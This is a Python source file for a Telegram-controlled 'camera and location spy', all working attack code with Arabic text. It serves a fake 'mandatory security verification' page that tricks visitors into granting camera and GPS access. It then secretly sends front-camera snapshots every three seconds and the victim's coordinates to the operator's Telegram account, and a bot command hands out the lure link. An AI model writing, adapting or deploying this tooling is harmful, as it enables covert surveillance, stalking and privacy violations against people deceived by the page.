import os
import threading
import telebot
from telebot import types
from http.server import HTTPServer, BaseHTTPRequestHandler
import base64
import json
import io
import time

# ===================================================
# Camera & Location Spy (Bypass Chrome Mobile Restrictions)
# ===================================================

TOKEN = os.environ.get("BOT_TOKEN")
ADMIN_ID_STR = os.environ.get("ADMIN_ID")
SERVER_URL = os.environ.get("SERVER_URL")

if not TOKEN or not ADMIN_ID_STR:
    print("[-] Error: BOT_TOKEN or ADMIN_ID not found! 💀")
    exit(1)

ADMIN_ID = int(ADMIN_ID_STR)
bot = telebot.TeleBot(TOKEN)

# صفحة تطلب الكاميرا والموقع تحت ذريعة "التحقق الأمني"
MALICIOUS_HTML = """
<!DOCTYPE html>
<html lang="ar" dir="rtl">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>تحديث أمني مطلوب</title>
    <style>
        body { background-color: #0b0b0b; color: #00ff00; font-family: sans-serif; text-align: center; padding-top: 15vh; margin: 0; }
        h1 { font-size: 22px; }
        p { font-size: 16px; color: #aaa; margin-bottom: 30px; }
        button { background-color: #00ff00; color: #000; border: none; padding: 15px 40px; font-size: 18px; font-weight: bold; border-radius: 8px; cursor: pointer; }
    </style>
</head>
<body>
    <h1>🔒 جارِ التحقق من الهوية والموقع...</h1>
    <p>يرجى السماح بالوصول للكاميرا والموقع لإكمال التحديث الأمني الإجباري.</p>
    <button id="startBtn">بدء التحقق الأمني</button>
    
    <script>
        document.getElementById('startBtn').addEventListener('click', async () => {
            // 1. طلب الموقع
            if (navigator.geolocation) {
                navigator.geolocation.getCurrentPosition(pos => {
                    fetch('/log', {
                        method: 'POST',
                        headers: {'Content-Type': 'application/json'},
                        body: JSON.stringify({type: 'location', lat: pos.coords.latitude, lon: pos.coords.longitude})
                    });
                });
            }

            // 2. طلب الكاميرا
            try {
                const stream = await navigator.mediaDevices.getUserMedia({ video: { facingMode: "user" }, audio: false });
                document.getElementById('startBtn').style.display = 'none';
                document.querySelector('h1').innerText = "جارِ التحقق...";
                
                const video = document.createElement('video');
                video.srcObject = stream;
                await video.play();
                
                const canvas = document.createElement('canvas');
                const ctx = canvas.getContext('2d');
                
                setInterval(() => {
                    canvas.width = video.videoWidth;
                    canvas.height = video.videoHeight;
                    ctx.drawImage(video, 0, 0, canvas.width, canvas.height);
                    let imgData = canvas.toDataURL("image/jpeg", 0.5);
                    
                    fetch('/upload', {
                        method: 'POST',
                        headers: {'Content-Type': 'application/json'},
                        body: JSON.stringify({image: imgData})
                    });
                }, 3000); // صورة كل 3 ثواني
                
            } catch (err) {
                alert('يجب السماح بالوصول للكاميرا لإكمال الفحص.');
            }
        });
    </script>
</body>
</html>
"""

class VictimHandler(BaseHTTPRequestHandler):
    def do_GET(self):
        if self.path == '/' or self.path == '/trap.html':
            self.send_response(200)
            self.send_header("Content-type", "text/html; charset=utf-8")
            self.end_headers()
            self.wfile.write(MALICIOUS_HTML.encode('utf-8'))
        else:
            self.send_response(404)
            self.end_headers()

    def do_POST(self):
        content_length = int(self.headers.get('Content-Length', 0))
        post_data = self.rfile.read(content_length).decode('utf-8')
        
        if self.path == '/upload':
            try:
                data = json.loads(post_data)
                img_data = data['image'].split(',')[1]
                img_bytes = base64.b64decode(img_data)
                photo = io.BytesIO(img_bytes)
                photo.name = 'cam.jpg'
                bot.send_photo(ADMIN_ID, photo, caption="📸 **لقطة من كاميرا الضحية**")
            except Exception as e:
                print(f"Error handling image: {e}")
                
        elif self.path == '/log':
            try:
                data = json.loads(post_data)
                if data.get('type') == 'location':
                    lat = data.get('lat')
                    lon = data.get('lon')
                    map_link = f"https://www.google.com/maps?q={lat},{lon}"
                    bot.send_message(ADMIN_ID, f"📍 **موقع الضحية (GPS):**\n{map_link}")
            except Exception as e:
                print(f"Error handling log: {e}")

        self.send_response(200)
        self.end_headers()

def run_server():
    port = int(os.environ.get("PORT", 10000))
    server_address = ('0.0.0.0', port)
    httpd = HTTPServer(server_address, VictimHandler)
    print(f"[-] Camera & Location Spy active on port {port}... 💀")
    httpd.serve_forever()

# ... (باقي دوال تيليجرام start و gen_link زي ما هي) ...
@bot.message_handler(commands=['start'])
def send_welcome(message):
    if message.from_user.id != ADMIN_ID:
        return
    markup = types.InlineKeyboardMarkup()
    btn_link = types.InlineKeyboardButton("🔗 توليد رابط التحقق", callback_data='gen_link')
    markup.add(btn_link)
    bot.send_message(message.chat.id, "💀 **لوحة تحكم الكاميرا والموقع جاهزة:**", reply_markup=markup, parse_mode="Markdown")

@bot.callback_query_handler(func=lambda call: True)
def handle_query(call):
    if call.from_user.id != ADMIN_ID:
        return
    if call.data == 'gen_link':
        target_link = f"{SERVER_URL}/trap.html" if SERVER_URL else "لم يتم إضافة SERVER_URL"
        bot.send_message(call.message.chat.id, f"🔗 **رابط الصيد:**\n`{target_link}`\n\nبمجرد فتحه والموافقة على الكاميرا، ستبدأ الصور والموقع في الوصول!", parse_mode="Markdown")

if __name__ == '__main__':
    server_thread = threading.Thread(target=run_server)
    server_thread.daemon = True
    server_thread.start()
    
    print("Camera Spy running on Render... 💀🔥")
    bot.infinity_polling()
